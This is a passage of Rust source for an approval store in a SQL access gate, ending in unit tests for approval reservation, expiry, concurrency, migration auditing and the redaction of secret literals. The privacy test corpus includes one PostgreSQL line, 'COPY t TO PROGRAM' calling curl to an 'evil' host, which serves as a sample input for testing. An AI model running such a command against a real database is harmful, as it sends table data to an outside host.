    let approval: ApprovalPolicy = serde_json::from_str(&approval_json).map_err(serde_to_sql)?;
    let classification: DecisionClassification =
        serde_json::from_str(&classification_json).map_err(serde_to_sql)?;

    Ok(ApprovalRecord {
        approval_id: row.get("approval_id")?,
        status: ApprovalStatus::from_db(&status_raw).map_err(anyhow_to_sql)?,
        request_id: row.get("request_id")?,
        request_hash: row.get("request_hash")?,
        session_id: row.get("session_id")?,
        prepared_statement: row
            .get::<_, Option<String>>("prepared_statement_json")?
            .map(|value| serde_json::from_str(&value).map_err(serde_to_sql))
            .transpose()?,
        actor: row.get("actor")?,
        actor_type: row.get("actor_type")?,
        app: row.get("app")?,
        tenant: row.get("tenant")?,
        env: row.get("env")?,
        raw_sql_redacted: row.get("raw_sql_redacted")?,
        raw_sql: row.get("raw_sql")?,
        sql_fingerprint: row.get("sql_fingerprint")?,
        classification,
        risk_level: risk_level_from_db(&risk_level_raw).map_err(anyhow_to_sql)?,
        reason: reason.clone(),
        reason_code: reason,
        matched_rule: row.get("matched_rule")?,
        policy_id: non_empty_opt(row.get::<_, String>("policy_id")?),
        policy_version: row.get("policy_version")?,
        policy_sha256: non_empty_opt(row.get::<_, String>("policy_sha256")?),
        approval,
        requested_at: created_at.clone(),
        created_at,
        expires_at: row.get("expires_at")?,
        resolved_at: row.get("resolved_at")?,
        resolved_by: row.get("resolved_by")?,
        resolution_reason: row.get("resolution_reason")?,
        resolution_comment: row.get("resolution_reason")?,
        revealed_at: row.get("revealed_at")?,
        revealed_by: row.get("revealed_by")?,
        reveal_audit_event_id: row.get("reveal_audit_event_id")?,
        execution_started_at: row.get("execution_started_at")?,
        executed_at: row.get("executed_at")?,
        execution_status: row.get("execution_status")?,
        execution_audit_event_id: row.get("execution_audit_event_id")?,
        execution_failure_reason: row.get("execution_failure_reason")?,
        created_audit_event_id: row.get("created_audit_event_id")?,
        resolved_audit_event_id: row.get("resolved_audit_event_id")?,
        context,
    })
}

fn serde_to_sql(error: serde_json::Error) -> rusqlite::Error {
    rusqlite::Error::FromSqlConversionFailure(0, rusqlite::types::Type::Text, Box::new(error))
}

fn anyhow_to_sql(error: anyhow::Error) -> rusqlite::Error {
    rusqlite::Error::FromSqlConversionFailure(
        0,
        rusqlite::types::Type::Text,
        Box::new(std::io::Error::new(
            std::io::ErrorKind::InvalidData,
            error.to_string(),
        )),
    )
}

fn reservation_block_reason(
    record: Option<&ApprovalRecord>,
    proof: &ApprovalRetryProof<'_>,
    classification_json: &str,
) -> &'static str {
    let Some(record) = record else {
        return "approval_not_found";
    };

    if record.status == ApprovalStatus::Rejected {
        return "approval_rejected";
    }
    if record.status == ApprovalStatus::Expired || expired(record) {
        return "approval_expired";
    }
    if record.status == ApprovalStatus::Executing {
        return "approval_execution_in_progress";
    }
    if record.status == ApprovalStatus::Executed || record.executed_at.is_some() {
        return "approval_already_consumed";
    }
    if matches!(
        record.status,
        ApprovalStatus::ExecutionFailed | ApprovalStatus::RequireManualReview
    ) {
        return "approval_already_consumed";
    }
    if record.status != ApprovalStatus::Approved {
        return "approval_not_approved";
    }
    if record.policy_id.as_deref() != Some(proof.policy_id)
        || record.policy_version != proof.policy_version
        || record.policy_sha256.as_deref() != Some(proof.policy_sha256)
    {
        return "approval_policy_changed";
    }
    if record.raw_sql.as_deref() != Some(proof.context.sql.as_str())
        || record.sql_fingerprint != proof.context.sql_fingerprint
    {
        return "approval_sql_mismatch";
    }
    if record.actor != proof.context.actor {
        return "approval_actor_mismatch";
    }
    if record.actor_type != actor_type_label(proof.context.actor_type) {
        return "approval_actor_type_mismatch";
    }
    if record.tenant != proof.context.tenant {
        return "approval_tenant_mismatch";
    }
    if record.env != proof.context.env {
        return "approval_env_mismatch";
    }
    if record.app.as_deref().unwrap_or("") != proof.context.app {
        return "approval_app_mismatch";
    }
    match serde_json::to_string(&record.classification) {
        Ok(stored) if stored == classification_json => "approval_not_approved",
        Ok(_) => "approval_classification_changed",
        Err(_) => "approval_store_corrupt",
    }
}

fn expired(record: &ApprovalRecord) -> bool {
    record.expires_at <= now_text()
}

fn now_text() -> String {
    Utc::now().to_rfc3339()
}

fn actor_type_label(actor_type: Option<ActorType>) -> &'static str {
    match actor_type {
        Some(ActorType::Human) => "human",
        Some(ActorType::Service) => "service",
        Some(ActorType::CiCd) => "ci_cd",
        Some(ActorType::AiAgent) => "ai_agent",
        None => "unknown",
    }
}

fn risk_label(risk: RiskLevel) -> &'static str {
    match risk {
        RiskLevel::Low => "LOW",
        RiskLevel::Medium => "MEDIUM",
        RiskLevel::High => "HIGH",
        RiskLevel::Critical => "CRITICAL",
    }
}

fn risk_level_from_db(value: &str) -> anyhow::Result<RiskLevel> {
    match value {
        "LOW" => Ok(RiskLevel::Low),
        "MEDIUM" => Ok(RiskLevel::Medium),
        "HIGH" => Ok(RiskLevel::High),
        "CRITICAL" => Ok(RiskLevel::Critical),
        other => bail!("approval_store_corrupt: unknown risk level {other}"),
    }
}

fn redacted_context(context: &RequestContext) -> RequestContext {
    let mut redacted = context.clone();
    let sql_normalized = redact_sql(&context.sql);
    redacted.sql = sql_normalized.clone();
    redacted.sql_fingerprint = crate::gate::classifier::fingerprint_sql(&sql_normalized);
    redacted.sql_normalized = sql_normalized;
    redacted.params = None;
    redacted
}

/// Approval evidence is PostgreSQL-only; mask through the PG adapter (Phase 7B).
fn redact_sql(sql: &str) -> String {
    crate::gate::masking::mask_pg_sql(sql).into_string()
}

fn approval_request_hash(context: &RequestContext, policy_version: &str) -> anyhow::Result<String> {
    let mut payload = serde_json::Map::new();
    payload.insert("request_id".to_string(), json!(context.request_id));
    payload.insert("actor".to_string(), json!(&context.actor));
    payload.insert(
        "actor_type".to_string(),
        json!(actor_type_label(context.actor_type)),
    );
    payload.insert("app".to_string(), json!(&context.app));
    payload.insert("tenant".to_string(), json!(&context.tenant));
    payload.insert("role".to_string(), json!(&context.role));
    payload.insert("host".to_string(), json!(&context.host));
    payload.insert("env".to_string(), json!(&context.env));
    if context.session_id.is_some() {
        payload.insert("session_id".to_string(), json!(&context.session_id));
    }
    if context.prepared_statement.is_some() {
        payload.insert(
            "prepared_statement".to_string(),
            json!(&context.prepared_statement),
        );
    }
    payload.insert(
        "sql_fingerprint".to_string(),
        json!(&context.sql_fingerprint),
    );
    payload.insert("operation".to_string(), json!(context.operation));
    payload.insert("target".to_string(), json!(&context.target));
    payload.insert("scope".to_string(), json!(context.scope));
    payload.insert("policy_version".to_string(), json!(policy_version));
    let payload = serde_json::Value::Object(payload);
    let canonical = serde_json::to_string(&payload)?;
    Ok(format!("{:x}", Sha256::digest(canonical.as_bytes())))
}

fn resolution_explain_for_record(
    record: &ApprovalRecord,
    approved: bool,
    reason_code: &str,
    original: &DecisionExplain,
) -> DecisionExplain {
    let decision = if approved {
        Decision::Allow
    } else {
        Decision::Block
    };
    let explanation = if approved {
        "Approval was granted for a request that originally required explicit approval."
    } else {
        "Approval was rejected; the original request remains blocked."
    };
    let mut explain = DecisionExplain::new(
        decision,
        reason_code,
        original.matched_rule.clone(),
        record.policy_version.clone(),
        original.risk_level,
        explanation,
        original.classification.clone(),
    );
    explain.policy_id = record
        .policy_id
        .clone()
        .or_else(|| original.policy_id.clone());
    explain.policy_sha256 = record
        .policy_sha256
        .clone()
        .or_else(|| original.policy_sha256.clone());
    explain
}

fn non_empty_or(value: &str, fallback: &str) -> String {
    if value.trim().is_empty() {
        fallback.to_string()
    } else {
        value.to_string()
    }
}

fn non_empty_opt(value: String) -> Option<String> {
    if value.trim().is_empty() || value == "unknown" {
        None
    } else {
        Some(value)
    }
}

#[cfg(test)]
mod tests {
    use std::fs;
    use std::path::PathBuf;
    use std::sync::atomic::Ordering;
    use std::sync::{Arc, Barrier};
    use std::thread;

    use rusqlite::params;
    use uuid::Uuid;

    use super::{ApprovalDecision, ApprovalRetryProof, ApprovalStatus, ApprovalStore};
    use crate::audit::logger::{request_received_event, AuditLogger};
    use crate::audit::verifier::test_support::read_events;
    use crate::gate::classifier::{
        analyze_sql, fingerprint_sql, normalize_sql_with_status, Operation, QueryType,
        ScopeEstimate, SqlTarget,
    };
    use crate::gate::types::{ActorType, RequestContext};
    use crate::policy::loader::ApprovalPolicy;
    use crate::policy::types::{Decision, DecisionExplain, RiskLevel};

    #[test]
    fn approval_record_preserves_explain_fields() {
        let fixture = approval_fixture();
        let context = write_context("UPDATE accounts SET name = 'alice'");
        let explain = approval_explain(&context);

        let record = fixture
            .store
            .create(&context, &explain, ApprovalPolicy::default())
            .expect("create approval");

        assert_eq!(record.reason_code, "write_requires_approval");
        assert_eq!(record.matched_rule, "prod.approval_required_write");
        assert_eq!(record.policy_version, "test-policy-v1");
        assert_eq!(record.risk_level, RiskLevel::High);
        assert_eq!(record.classification.operation, context.operation);
        assert_eq!(
            record.raw_sql_redacted.as_deref(),
            Some("update accounts set name = $1")
        );
        assert_eq!(
            record.raw_sql.as_deref(),
            Some("UPDATE accounts SET name = 'alice'")
        );
        assert!(!serde_json::to_string(&record)
            .expect("serialize approval")
            .contains("UPDATE accounts SET name = 'alice'"));

        let resolved = fixture
            .store
            .resolve(
                &record.approval_id,
                "approver",
                ApprovalDecision::Reject,
                Some("unit reject".to_string()),
            )
            .expect("resolve approval");

        assert_eq!(resolved.status, ApprovalStatus::Rejected);
        assert_eq!(resolved.reason_code, record.reason_code);
        assert_eq!(resolved.matched_rule, record.matched_rule);
        assert_eq!(resolved.risk_level, record.risk_level);
    }

    #[test]
    fn approval_resolution_is_immutable() {
        let fixture = approval_fixture();
        let context = write_context("UPDATE accounts SET name = 'alice'");
        let explain = approval_explain(&context);
        let record = fixture
            .store
            .create(&context, &explain, ApprovalPolicy::default())
            .expect("create approval");

        fixture
            .store
            .resolve(
                &record.approval_id,
                "approver",
                ApprovalDecision::Reject,
                None,
            )
            .expect("first resolve");

        let error = fixture
            .store
            .resolve(
                &record.approval_id,
                "approver",
                ApprovalDecision::Approve,
                None,
            )
            .expect_err("second resolve must fail");

        assert!(error.to_string().contains("already resolved"));
    }

    #[test]
    fn approved_retry_reservation_is_single_use() {
        let fixture = approval_fixture();
        let context = write_context("UPDATE accounts SET name = 'alice'");
        let explain = approval_explain(&context);
        let record = fixture
            .store
            .create(&context, &explain, ApprovalPolicy::default())
            .expect("create approval");
        fixture
            .store
            .resolve(
                &record.approval_id,
                "approver",
                ApprovalDecision::Approve,
                None,
            )
            .expect("approve");

        let proof = ApprovalRetryProof {
            context: &context,
            policy_id: "test-policy",
            policy_version: "test-policy-v1",
            policy_sha256: "test-sha256",
        };
        let executing = fixture
            .store
            .reserve_for_execution(&record.approval_id, proof.clone())
            .expect("reserve once");
        assert_eq!(executing.status, ApprovalStatus::Executing);

        let blocked = fixture
            .store
            .reserve_for_execution(&record.approval_id, proof)
            .expect_err("second reserve blocks");
        assert_eq!(blocked.reason, "approval_execution_in_progress");
    }

    #[test]
    fn executed_approval_cannot_be_reserved_again() {
        let fixture = approval_fixture();
        let context = write_context("UPDATE accounts SET name = 'alice'");
        let record = fixture
            .store
            .create(
                &context,
                &approval_explain(&context),
                ApprovalPolicy::default(),
            )
            .expect("create approval");
        fixture
            .store
            .resolve(
                &record.approval_id,
                "approver",
                ApprovalDecision::Approve,
                None,
            )
            .expect("approve");
        let proof = retry_proof(&context);

        fixture
            .store
            .reserve_for_execution(&record.approval_id, proof.clone())
            .expect("reserve");
        fixture
            .store
            .mark_executed(&record.approval_id, "audit-event-1")
            .expect("mark executed");

        let blocked = fixture
            .store
            .reserve_for_execution(&record.approval_id, proof)
            .expect_err("executed approval blocks");
        assert_eq!(blocked.reason, "approval_already_consumed");
    }

    #[test]
    fn retry_with_different_actor_is_blocked_without_reservation() {
        let fixture = approval_fixture();
        let context = write_context("UPDATE accounts SET name = 'alice'");
        let record = fixture
            .store
            .create(
                &context,
                &approval_explain(&context),
                ApprovalPolicy::default(),
            )
            .expect("create approval");
        fixture
            .store
            .resolve(
                &record.approval_id,
                "approver",
                ApprovalDecision::Approve,
                None,
            )
            .expect("approve");

        let mut mismatched = context.clone();
        mismatched.actor = "mallory".to_string();
        let blocked = fixture
            .store
            .reserve_for_execution(&record.approval_id, retry_proof(&mismatched))
            .expect_err("actor mismatch blocks");

        assert_eq!(blocked.reason, "approval_actor_mismatch");
        let current = fixture
            .store
            .get(&record.approval_id)
            .expect("get")
            .expect("record");
        assert_eq!(current.status, ApprovalStatus::Approved);
    }

    #[test]
    fn expired_approval_cannot_be_reserved() {
        let fixture = approval_fixture();
        let context = write_context("UPDATE accounts SET name = 'alice'");
        let record = fixture
            .store
            .create(
                &context,
                &approval_explain(&context),
                ApprovalPolicy::default(),
            )
            .expect("create approval");
        fixture
            .store
            .resolve(
                &record.approval_id,
                "approver",
                ApprovalDecision::Approve,
                None,
            )
            .expect("approve");
        let conn = rusqlite::Connection::open(&fixture.path).expect("open sqlite");
        conn.execute(
            "UPDATE approvals SET expires_at = ?1 WHERE approval_id = ?2",
            params!["2000-01-01T00:00:00+00:00", &record.approval_id],
        )
        .expect("expire approval");

        let blocked = fixture
            .store
            .reserve_for_execution(&record.approval_id, retry_proof(&context))
            .expect_err("expired blocks");

        assert_eq!(blocked.reason, "approval_expired");
    }

    #[test]
    fn parallel_reservation_allows_exactly_one_executor() {
        let fixture = approval_fixture();
        let context = write_context("UPDATE accounts SET name = 'alice'");
        let record = fixture
            .store
            .create(
                &context,
                &approval_explain(&context),
                ApprovalPolicy::default(),
            )
            .expect("create approval");
        fixture
            .store
            .resolve(
                &record.approval_id,
                "approver",
                ApprovalDecision::Approve,
                None,
            )
            .expect("approve");
        let store = Arc::new(ApprovalStore::new(&fixture.path).expect("approval store clone"));
        let barrier = Arc::new(Barrier::new(8));
        let mut handles = Vec::new();
        for _ in 0..8 {
            let store = store.clone();
            let barrier = barrier.clone();
            let context = context.clone();
            let approval_id = record.approval_id.clone();
            handles.push(thread::spawn(move || {
                barrier.wait();
                store
                    .reserve_for_execution(&approval_id, retry_proof(&context))
                    .is_ok()
            }));
        }

        let successes = handles
            .into_iter()
            .map(|handle| handle.join().expect("join"))
            .filter(|success| *success)
            .count();
        assert_eq!(successes, 1);
    }

    #[test]
    fn corrupt_approval_sqlite_fails_fast() {
        let fixture = approval_fixture();
        fs::write(&fixture.path, "{ bad approval\n").expect("corrupt approval db");

        let error = ApprovalStore::new(&fixture.path).expect_err("corrupt db must fail");

        assert!(
            error.to_string().contains("file is not a database")
                || error.to_string().contains("approval_store_corrupt")
                || error
                    .to_string()
                    .contains("database disk image is malformed")
        );
    }

    #[test]
    fn pre_migration_pending_without_raw_sql_is_expired_on_open() {
        let fixture = approval_fixture();
        let context = write_context("UPDATE accounts SET name = 'legacy' WHERE id = 7");
        let record = fixture
            .store
            .create(
                &context,
                &approval_explain(&context),
                ApprovalPolicy::default(),
            )
            .expect("create pending approval");
        let conn = rusqlite::Connection::open(&fixture.path).expect("open approval sqlite");
        conn.execute(
            "UPDATE approvals SET raw_sql = NULL WHERE approval_id = ?1",
            params![record.approval_id],
        )
        .expect("simulate pre-migration record");
        drop(conn);

        let reopened = ApprovalStore::new(&fixture.path).expect("reopen and migrate store");
        let migrated = reopened
            .get(&record.approval_id)
            .expect("read migrated approval")
            .expect("approval remains as evidence");
        assert_eq!(migrated.status, ApprovalStatus::Expired);
        assert_eq!(
            migrated.resolution_reason.as_deref(),
            Some("full_sql_unavailable")
        );
        assert!(migrated.raw_sql.is_none());
    }

    #[test]
    fn full_sql_migration_warns_and_writes_one_counted_audit_event() {
        let fixture = approval_fixture();
        let first_context = write_context("UPDATE accounts SET name = 'legacy-one' WHERE id = 7");
        let second_context = write_context("UPDATE accounts SET name = 'legacy-two' WHERE id = 8");
        let first = fixture
            .store
            .create(
                &first_context,
                &approval_explain(&first_context),
                ApprovalPolicy::default(),
            )
            .expect("create first pending approval");
        let second = fixture
            .store
            .create(
                &second_context,
                &approval_explain(&second_context),
                ApprovalPolicy::default(),
            )
            .expect("create second pending approval");
        let conn = rusqlite::Connection::open(&fixture.path).expect("open approval sqlite");
        conn.execute(
            "UPDATE approvals SET raw_sql = NULL WHERE approval_id IN (?1, ?2)",
            params![first.approval_id, second.approval_id],
        )
        .expect("simulate two pre-migration records");
        drop(conn);

        let audit_path = fixture.dir.join("migration-audit.wal");
        let audit_logger = AuditLogger::new(&audit_path).expect("create migration audit logger");
        let warning_emissions_before = super::MIGRATION_WARN_EMISSIONS.load(Ordering::SeqCst);
        let matching_warning_emissions_before =
            super::MIGRATION_WARN_TWO_PENDING_EMISSIONS.load(Ordering::SeqCst);
        let reopened = ApprovalStore::with_options_and_audit(
            &fixture.path,
            super::DEFAULT_APPROVAL_TTL_SECONDS,
            super::DEFAULT_APPROVAL_EXECUTING_STALE_SECONDS,
            &audit_logger,
        )
        .expect("reopen with migration audit");

        assert_eq!(reopened.startup_migration_report().affected_count(), 2);
        assert!(reopened
            .startup_migration_report()
            .expired
            .iter()
            .all(|entry| entry.previous_status == "PENDING"));
        assert!(
            super::MIGRATION_WARN_EMISSIONS.load(Ordering::SeqCst) > warning_emissions_before,
            "migration warning emission must be invoked"
        );
        assert!(
            super::MIGRATION_WARN_TWO_PENDING_EMISSIONS.load(Ordering::SeqCst)
                > matching_warning_emissions_before,
            "migration warning must log affected/pending/approved counts as 2/2/0"
        );

        let events = read_events(&audit_path);
        assert_eq!(events.len(), 1);
        assert_eq!(
            events[0]["event_type"],
            "approval_expired_full_sql_unavailable"
        );
        assert_eq!(events[0]["payload"]["affected_count"], 2);
        let approvals = events[0]["payload"]["approvals"]
            .as_array()
            .expect("approval list in migration audit");
        assert_eq!(approvals.len(), 2);
        assert!(approvals
            .iter()
            .all(|entry| entry["previous_status"] == "PENDING"));
    }

    #[test]
    fn full_sql_migration_does_not_expire_records_when_audit_commit_fails() {
        let fixture = approval_fixture();
        let context = write_context("UPDATE accounts SET name = 'legacy' WHERE id = 9");
        let record = fixture
            .store
            .create(
                &context,
                &approval_explain(&context),
                ApprovalPolicy::default(),
            )
            .expect("create pending approval");
        let conn = rusqlite::Connection::open(&fixture.path).expect("open approval sqlite");
        conn.execute(
            "UPDATE approvals SET raw_sql = NULL WHERE approval_id = ?1",
            params![record.approval_id],
        )
        .expect("simulate pre-migration record");
        drop(conn);

        let audit_path = fixture.dir.join("failing-migration-audit.wal");
        let audit_logger = AuditLogger::new(&audit_path).expect("create migration audit logger");
        audit_logger.set_fail_commits(true);
        ApprovalStore::with_options_and_audit(
            &fixture.path,
            super::DEFAULT_APPROVAL_TTL_SECONDS,
            super::DEFAULT_APPROVAL_EXECUTING_STALE_SECONDS,
            &audit_logger,
        )
        .expect_err("migration must fail closed when audit commit fails");

        let conn = rusqlite::Connection::open(&fixture.path).expect("reopen approval sqlite");
        let status: String = conn
            .query_row(
                "SELECT status FROM approvals WHERE approval_id = ?1",
                params![record.approval_id],
                |row| row.get(0),
            )
            .expect("read unchanged status");
        assert_eq!(status, "PENDING");
    }

    #[test]
    fn utility_literal_privacy_corpus_is_fail_closed_in_all_three_evidence_sinks() {
        let fixture = approval_fixture();
        let corpus = [
            ("prepare", "PREPARE p AS SELECT * FROM t WHERE x='s3cret'"),
            ("execute", "EXECUTE p('s3cret')"),
            ("create_table_as", "CREATE TABLE n AS SELECT * FROM t WHERE x='s3cret'"),
            ("create_view", "CREATE VIEW v AS SELECT * FROM t WHERE x='s3cret'"),
            (
                "create_materialized_view",
                "CREATE MATERIALIZED VIEW m AS SELECT * FROM t WHERE x='s3cret'",
            ),
            ("create_policy", "CREATE POLICY p ON t USING (a = 's3cret')"),
            (
                "create_table_check",
                "CREATE TABLE t_check (a text CHECK (a <> 's3cret'))",
            ),
            (
                "create_table_default",
                "CREATE TABLE t_default (a text DEFAULT 's3cret')",
            ),
            (
                "alter_table_default",
                "ALTER TABLE t ALTER COLUMN a SET DEFAULT 's3cret'",
            ),
            (
                "create_partial_index",
                "CREATE INDEX i ON t (a) WHERE a='s3cret'",
            ),
            (
                "create_trigger_when",
                "CREATE TRIGGER tr BEFORE UPDATE ON t FOR EACH ROW WHEN (NEW.a='s3cret') EXECUTE FUNCTION f()",
            ),
            ("comment", "COMMENT ON TABLE t IS 's3cret'"),
            ("security_label", "SECURITY LABEL ON TABLE t IS 's3cret'"),
            (
                "copy_program",
                "COPY t TO PROGRAM 'curl http://evil/s3cret'",
            ),
            ("copy_file", "COPY t FROM '/tmp/s3cret.csv'"),
            (
                "alter_database_set",
                "ALTER DATABASE d SET search_path = 's3cret'",
            ),
            (
                "alter_role_set",
                "ALTER ROLE alice SET application_name = 's3cret'",
            ),
            (
                "create_server_option",
                "CREATE SERVER s FOREIGN DATA WRAPPER postgres_fdw OPTIONS (host 's3cret')",
            ),
        ];

        for (name, sql) in corpus {
            let context = privacy_corpus_context(sql);
            let safe = normalize_sql_with_status(sql);
            assert!(safe.normalization_failed, "{name}: expected fail-closed");
            assert_eq!(safe.sql_normalized, "<unparseable>", "{name}");

            let record = fixture
                .store
                .create(
                    &context,
                    &approval_explain(&context),
                    ApprovalPolicy::default(),
                )
                .unwrap_or_else(|error| panic!("{name}: create approval: {error}"));
            let event = request_received_event(&context);
            for (sink, value) in [
                ("sql_normalized", safe.sql_normalized.as_str()),
                (
                    "raw_sql_redacted",
                    record.raw_sql_redacted.as_deref().unwrap_or_default(),
                ),
                (
                    "stored_context_normalized",
                    record.context.sql_normalized.as_str(),
                ),
                ("audit_normalized", event.sql.normalized.as_str()),
                ("audit_raw", event.sql.raw.as_str()),
            ] {
                assert!(!value.contains("s3cret"), "{name}/{sink} leaked: {value}");
            }
            assert_eq!(record.raw_sql_redacted.as_deref(), Some("<unparseable>"));
            assert_eq!(event.sql.normalized, "<unparseable>");
            assert_eq!(event.sql.raw, "<unparseable>");
            println!("UTILITY_PRIVACY_CASE={name} RESULT=fail_closed");
        }
    }

    #[test]
    fn parameterized_statement_corpus_keeps_using_placeholders_in_all_evidence_sinks() {
        let fixture = approval_fixture();
        let corpus = [
            ("insert_values", "INSERT INTO t(a) VALUES ('s3cret')"),
            ("where_cast", "SELECT * FROM t WHERE x='s3cret'::text"),
            ("interval", "SELECT INTERVAL 's3cret'"),
            ("array", "SELECT ARRAY['s3cret']"),
            ("function_argument", "SELECT f('s3cret')"),
            ("set", "SET application_name = 's3cret'"),
            (
                "merge",
                "MERGE INTO t USING s ON t.id=s.id WHEN MATCHED THEN UPDATE SET a='s3cret'",
            ),
            ("update", "UPDATE t SET a='s3cret' WHERE id=1"),
            ("alter_role_password", "ALTER ROLE alice PASSWORD 's3cret'"),
            ("create_role_password", "CREATE ROLE bob PASSWORD 's3cret'"),
            (
                "create_function_body",
                "CREATE FUNCTION f() RETURNS text LANGUAGE sql AS 'SELECT ''s3cret'''",
            ),
            (
                "create_subscription",
                "CREATE SUBSCRIPTION sub CONNECTION 's3cret' PUBLICATION pub WITH (connect = false)",
            ),
            (
                "declare_cursor",
                "DECLARE c CURSOR FOR SELECT * FROM t WHERE a='s3cret'",
            ),
            (
                "explain_select",
                "EXPLAIN SELECT * FROM t WHERE a='s3cret'",
            ),
        ];

        for (name, sql) in corpus {
            let context = privacy_corpus_context(sql);
            let safe = normalize_sql_with_status(sql);
            assert!(
                !safe.normalization_failed,
                "{name}: unexpectedly failed closed"
            );
            assert!(
                safe.sql_normalized.contains("$1"),
                "{name}: {}",
                safe.sql_normalized
            );
            let record = fixture
                .store
                .create(
                    &context,
                    &approval_explain(&context),
                    ApprovalPolicy::default(),
                )
                .unwrap_or_else(|error| panic!("{name}: create approval: {error}"));
            let event = request_received_event(&context);
            for (sink, value) in [
                ("sql_normalized", safe.sql_normalized.as_str()),
                (
                    "raw_sql_redacted",
                    record.raw_sql_redacted.as_deref().unwrap_or_default(),
                ),
                ("audit_normalized", event.sql.normalized.as_str()),
                ("audit_raw", event.sql.raw.as_str()),
            ] {
                assert!(!value.contains("s3cret"), "{name}/{sink} leaked: {value}");
                assert!(
                    value.contains("$1"),
                    "{name}/{sink} lost placeholder: {value}"
                );
            }
            println!(
                "PARAMETERIZED_PRIVACY_CASE={name} NORMALIZED={}",
                safe.sql_normalized
            );
        }
    }

    #[test]
    fn fail_closed_fingerprint_collision_cannot_execute_different_exact_sql() {
        let fixture = approval_fixture();
        let approved_context = fail_closed_context("COMMENT ON TABLE t IS 'first-secret'");
        let different_context = fail_closed_context("COMMENT ON TABLE t IS 'second-secret'");
        assert_eq!(approved_context.sql_normalized, "<unparseable>");
        assert_eq!(
            approved_context.sql_fingerprint,
            different_context.sql_fingerprint
        );

        let record = fixture
            .store
            .create(
                &approved_context,
                &approval_explain(&approved_context),
                ApprovalPolicy::default(),
            )
            .expect("create fail-closed approval");
        fixture
            .store
            .mark_sql_revealed(&record.approval_id, "approver", "reveal-audit-id")
            .expect("record exact SQL reveal");
        fixture
            .store
            .resolve(
                &record.approval_id,
                "approver",
                ApprovalDecision::Approve,
                None,
            )
            .expect("approve exact SQL");

        let error = fixture
            .store
            .reserve_for_execution(&record.approval_id, retry_proof(&different_context))
            .expect_err("different exact SQL must not reuse fail-closed fingerprint");
        assert_eq!(error.reason, "approval_sql_mismatch");
    }

    struct ApprovalFixture {
        store: ApprovalStore,
        path: PathBuf,
        dir: PathBuf,
    }

    impl Drop for ApprovalFixture {
        fn drop(&mut self) {
            let _ = fs::remove_dir_all(&self.dir);
        }
    }

    fn approval_fixture() -> ApprovalFixture {
        let dir = std::env::temp_dir().join(format!("axis-approval-test-{}", Uuid::new_v4()));
        fs::create_dir_all(&dir).expect("create temp dir");
        let path = dir.join("approvals.sqlite");
        let store = ApprovalStore::new(&path).expect("approval store");
        ApprovalFixture { store, path, dir }
    }

    fn write_context(sql: &str) -> RequestContext {
        let analysis = analyze_sql(sql, "prod", "prod_main").expect("analyze SQL");
        RequestContext {
            request_id: Uuid::new_v4(),
            actor: "alice".to_string(),
            actor_type: Some(ActorType::Human),
            app: "unit-test".to_string(),
            tenant: "tenant-a".to_string(),
            role: "dba".to_string(),
            host: "localhost".to_string(),
            env: "prod".to_string(),
            session_id: None,
            prepared_statement: None,
            sql: sql.to_string(),
            sql_normalized: analysis.sql_normalized,
            sql_fingerprint: analysis.sql_fingerprint,
            query_type: analysis.query_type,
            operation: analysis.operation,
            target: analysis.target,
            scope: analysis.scope,
            risk_signals: analysis.risk_signals,
            params: None,
            trusted_context: None,
            identity_conflicts: Vec::new(),
        }
    }

    fn privacy_corpus_context(sql: &str) -> RequestContext {
        let parser_normalized = pg_query::normalize(sql).expect("corpus SQL must parse");
        RequestContext {
            request_id: Uuid::new_v4(),
            actor: "alice".to_string(),
            actor_type: Some(ActorType::Human),
            app: "privacy-corpus".to_string(),
            tenant: "tenant-a".to_string(),
            role: "dba".to_string(),
            host: "localhost".to_string(),
            env: "prod".to_string(),
            session_id: None,
            prepared_statement: None,
            sql: sql.to_string(),
            sql_fingerprint: fingerprint_sql(&parser_normalized),
            sql_normalized: parser_normalized,
            query_type: QueryType::Ddl,
            operation: Operation::Ddl,
            target: SqlTarget::default(),
            scope: ScopeEstimate::Unknown,
            risk_signals: vec!["privacy_corpus".to_string()],
            params: None,
            trusted_context: None,
            identity_conflicts: Vec::new(),
        }
    }

    fn fail_closed_context(sql: &str) -> RequestContext {
        let mut context = privacy_corpus_context(sql);
        let safe = normalize_sql_with_status(sql);
        context.sql_fingerprint = fingerprint_sql(&safe.sql_normalized);
        context.sql_normalized = safe.sql_normalized;
        context
    }

    fn approval_explain(context: &RequestContext) -> DecisionExplain {
        DecisionExplain::new(
            Decision::RequireApproval,
            "write_requires_approval",
            "prod.approval_required_write",
            "test-policy-v1",
            RiskLevel::High,
            "Production write requires explicit approval before execution.",
            context.classification_summary(),
        )
        .with_policy_integrity("test-policy", "test-sha256")
    }

    fn retry_proof(context: &RequestContext) -> ApprovalRetryProof<'_> {
        ApprovalRetryProof {
            context,
            policy_id: "test-policy",
            policy_version: "test-policy-v1",
            policy_sha256: "test-sha256",
        }
    }
}
